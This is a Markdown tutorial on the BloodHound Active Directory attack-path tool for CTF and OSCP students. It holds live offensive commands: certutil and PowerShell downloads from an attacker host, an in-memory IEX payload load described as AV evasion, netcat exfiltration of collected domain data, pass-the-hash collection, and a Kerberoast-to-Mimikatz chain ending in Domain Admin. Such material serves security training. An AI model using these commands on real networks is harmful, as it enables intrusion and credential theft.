# 🩸 BloodHound — AD Attack Path Visualization Tool

> A practical guide for penetration testers, CTF players, and OSCP students.

---

## 📌 What is BloodHound?

BloodHound is an **open-source Active Directory (AD) enumeration tool** that uses graph theory to reveal hidden relationships and attack paths inside Windows AD environments.

It answers the most important pentest question:

> *"How do I get from this low-privilege account to Domain Admin?"*

Instead of manually chaining dozens of PowerView commands, BloodHound **visualizes the entire attack surface as an interactive graph** — nodes (users, computers, groups) connected by edges (permissions, sessions, memberships).

---

## 🧠 Core Concept — Why Graph View?

```
Normal thinking:    john → IT-Group → WEB-SERVER → DA-Session → Domain Admin
Manual effort:      4 separate PowerView queries + manual correlation

BloodHound:         One click → Shortest path rendered visually
```

**BloodHound uses Neo4j** (a graph database) under the hood. Every AD object is a node; every relationship is an edge. Cypher queries traverse these relationships in milliseconds — even across thousands of objects.

---

## ⚙️ Installation

### Option A — Legacy BloodHound on Kali Linux (apt)

```bash
# 1. Install Neo4j (graph database backend)
sudo apt update && sudo apt install -y neo4j bloodhound

# 2. Start Neo4j
sudo neo4j start

# 3. Set Neo4j password
#    Open browser → http://localhost:7474
#    Default creds: neo4j / neo4j → set new password (e.g. bloodhound)

# 4. Launch BloodHound
bloodhound &
#    Login with: neo4j / bloodhound
```

### Option B — BloodHound Community Edition (CE) via Docker

```bash
# 1. Install Docker
sudo apt install -y docker.io docker-compose
sudo systemctl enable docker --now

# 2. Clone & start BloodHound CE
git clone https://github.com/SpecterOps/BloodHound.git
cd BloodHound
cp examples/docker-compose/docker-compose.yml docker-compose.yml
sudo docker-compose up -d

# 3. Get initial password
sudo docker logs bloodhound-app 2>&1 | grep "Initial Password"

# 4. Open browser → http://localhost:8080
#    Username: admin  |  Password: (from logs above)
```

---

## 📡 Data Collection — SharpHound & BloodHound-Python

BloodHound is only a **viewer**. You need a **collector** to gather AD data first.

### Collector 1 — SharpHound (Windows)

SharpHound is a C# binary/PowerShell script that runs **on a Windows machine inside the domain** and collects AD data via LDAP and SMB.

#### How SharpHound reaches the victim machine (CTF/Lab workflow)

```
STEP 1 — Host SharpHound on Kali:
python3 -m http.server 80

STEP 2 — Download on victim (choose one method):

# Method A: certutil (built-in, no AV needed)
certutil -urlcache -split -f http://KALI_IP/SharpHound.exe SharpHound.exe

# Method B: PowerShell
(New-Object Net.WebClient).DownloadFile('http://KALI_IP/SharpHound.exe','SharpHound.exe')

# Method C: Evil-WinRM built-in upload
evil-winrm -i TARGET_IP -u user -p pass
*Evil-WinRM* PS> upload /home/kali/SharpHound.exe

# Method D: SMB share (impacket)
# Kali:
impacket-smbserver share . -smb2support
# Victim:
copy \\KALI_IP\share\SharpHound.exe .
```

#### Run SharpHound

```powershell
# Full collection (most data, more noise)
.\SharpHound.exe -c All

# Quiet — LDAP only, no SMB connections to machines
.\SharpHound.exe -c DCOnly

# With delay (OPSEC)
.\SharpHound.exe -c All --throttle 1000 --jitter 20

# PowerShell version (if .exe blocked)
Import-Module .\SharpHound.ps1
Invoke-BloodHound -CollectionMethod All

# In-memory load (AV evasion)
IEX (New-Object Net.WebClient).DownloadString('http://KALI_IP/SharpHound.ps1')
Invoke-BloodHound -CollectionMethod All -ZipFilename results.zip
```

#### Transfer ZIP back to Kali

```powershell
# Method A: SMB share
copy BloodHound_results.zip \\KALI_IP\share\

# Method B: Evil-WinRM download
*Evil-WinRM* PS> download BloodHound_results.zip

# Method C: Netcat
# Kali:   nc -lvnp 4444 > results.zip
# Victim: nc.exe KALI_IP 4444 < BloodHound_results.zip
```

#### What's inside the ZIP?

```
BloodHound_20231015_123456.zip
├── computers.json    → Machine objects, OS version, sessions, local admins
├── users.json        → User accounts, password info, flags (ASREP, SPN, etc.)
├── groups.json       → Group memberships (nested too)
├── domains.json      → Domain info, trust relationships
├── gpos.json         → Group Policy Objects
├── ous.json          → Organizational Units structure
└── containers.json   → AD Containers (Builtin, Users, etc.)
```

Each JSON file maps AD objects as **nodes** and their relationships as **edges** — this becomes the graph BloodHound renders.

---

### Collector 2 — BloodHound-Python (Linux / No Windows access needed)

When you only have **credentials** but no Windows foothold yet:

```bash
# Install
pip3 install bloodhound

# Fix DNS first (important!)
echo "DC_IP  DOMAIN.LOCAL dc01.domain.local" | sudo tee -a /etc/hosts

# Basic collection
bloodhound-python -d corp.local -u john -p 'Password123!' \
  -ns DC_IP -c All --zip

# Pass-the-Hash (if you have NTLM hash)
bloodhound-python -d corp.local -u john \
  --hashes :NTLM_HASH -ns DC_IP -c All --zip

# Quiet collection — LDAP only, no machine connections
bloodhound-python -d corp.local -u john -p 'Password123!' \
  -ns DC_IP -c DCOnly --zip
```

---

## 📥 Importing Data into BloodHound

```
GUI steps:
1. Open BloodHound
2. Top-right → Upload icon (↑)
3. Select the .zip file
4. Wait for import progress bar
5. Go to Graph tab — data is ready!
```

---

## 🔍 Key Workflow After Import

```
1. Search your current user (e.g. "john@corp.local")
2. Right-click → "Mark as Owned"  ← IMPORTANT
3. Run: "Shortest Paths from Owned Principals"
4. Run pre-built queries:
   - Find AS-REP Roastable Users
   - Find Kerberoastable Users (High Value)
   - Find Principals with DCSync Rights
   - Computers where Domain Users = Local Admin
   - Shortest Paths to Domain Admins
```

---

## ⚔️ Important Edges — Quick Reference

| Edge | What it means | Quick Exploit |
|---|---|---|
| `GenericAll` | Full control over object | Reset password / Add to group |
| `GenericWrite` | Write certain properties | Set SPN → Kerberoast |
| `WriteDACL` | Modify ACL | Grant self GenericAll |
| `WriteOwner` | Change ownership | Take owner → WriteDACL |
| `ForceChangePassword` | Reset password without knowing old | `changepasswd.py` |
| `AddMember` | Add users to group | Add self to DA group |
| `AdminTo` | Local admin on machine | PSExec / Evil-WinRM |
| `HasSession` | User logged into machine | Mimikatz → steal hash |
| `DCSync` | Replicate domain hashes | `secretsdump.py -just-dc` |
| `ReadLAPSPassword` | Read local admin password from AD | `pyLAPS.py --action get` |
| `AllowedToDelegate` | Impersonate users to service | Rubeus S4U attack |
| `AllowedToAct` | RBCD — delegate to self | PowerMad + Rubeus |

---

## 🔗 Typical Attack Chain (OSCP Style)

```
[Low Priv User]
      │
      │ BloodHound shows GenericWrite on svc_account
      ▼
[Set SPN on svc_account]  → Set-DomainObject -Set @{spn='fake/spn'}
      │
      │ Now Kerberoastable
      ▼
[Kerberoast]  → Rubeus.exe kerberoast / GetUserSPNs.py
      │
      │ hashcat -m 13100 → Password cracked
      ▼
[svc_account compromised]
      │
      │ BloodHound: svc_account → AdminTo → DB-SERVER
      │ BloodHound: DB-SERVER → HasSession → DA_ADMIN
      ▼
[Lateral Move to DB-SERVER]  → psexec.py / evil-winrm
      │
      │ Mimikatz → sekurlsa::logonpasswords → DA hash
      ▼
[Pass-the-Hash → Domain Controller]
      │
      ▼
   🏆 DOMAIN ADMIN
```

---

## 🔎 Useful Custom Cypher Queries

```cypher
-- Kerberoastable users
MATCH (u:User {hasspn:true, enabled:true}) RETURN u.name

-- ASREP Roastable users
MATCH (u:User {dontreqpreauth:true, enabled:true}) RETURN u.name

-- Where is Domain Admin logged in?
MATCH (c:Computer)-[:HasSession]->(u:User)-[:MemberOf*1..]->
(:Group {name:"DOMAIN ADMINS@CORP.LOCAL"})
RETURN c.name, u.name

-- Dangerous ACLs (non-admin users with powerful rights)
MATCH (u:User)-[r:GenericAll|GenericWrite|WriteDACL|WriteOwner|ForceChangePassword]->(v)
WHERE u.enabled = true
RETURN u.name, type(r), v.name

-- ReadLAPSPassword rights
MATCH (u)-[:ReadLAPSPassword]->(c:Computer) RETURN u.name, c.name
```

---

## 🚩 Common Mistakes to Avoid

| Mistake | Fix |
|---|---|
| Graph is empty after import | Check Neo4j is running: `sudo neo4j status` |
| "No paths found" | Node names are case-sensitive — use `USER@DOMAIN.LOCAL` |
| BloodHound-python no data | Add DC to `/etc/hosts`; use `-ns DC_IP` flag |
| Session data missing | Session collection needs SMB (port 445) access |
| Forgot "Mark as Owned" | Do this first — drives "Shortest Paths from Owned" |
| SharpHound ZIP not found | Check current directory: `dir *.zip` |

---

## 🛡️ Defensive Use (Blue Team)

```
Blue teams use the same BloodHound data to:
→ Find and remove unnecessary attack paths
→ Identify over-privileged accounts
→ Detect Kerberoastable service accounts → migrate to gMSA
→ Audit dangerous ACLs regularly
→ Ensure LAPS is deployed on all machines
→ Monitor: Event ID 4662 (DCSync), 4728 (group changes)
```

---

## 📚 Further Learning

| Resource | Link |
|---|---|
| BloodHound Official Docs | https://bloodhound.readthedocs.io |
| BloodHound CE (SpecterOps) | https://github.com/SpecterOps/BloodHound |
| SharpHound Releases | https://github.com/BloodHoundAD/SharpHound |
| BloodHound-Python | https://github.com/dirkjanm/BloodHound.py |
| GOAD — Practice AD Lab | https://github.com/Orange-Cyberdefense/GOAD |
| HTB Machine: Forest | https://app.hackthebox.com/machines/Forest |
| HTB Machine: Sauna | https://app.hackthebox.com/machines/Sauna |
| HTB Machine: Blackfield | https://app.hackthebox.com/machines/Blackfield |
| TryHackMe: Hacking AD | https://tryhackme.com/room/activedirectorybasics |
| Cypher Query Reference | https://neo4j.com/docs/cypher-manual/current/ |


---

*Guide written for educational purposes — CTF, OSCP lab practice, and authorized penetration testing only.*
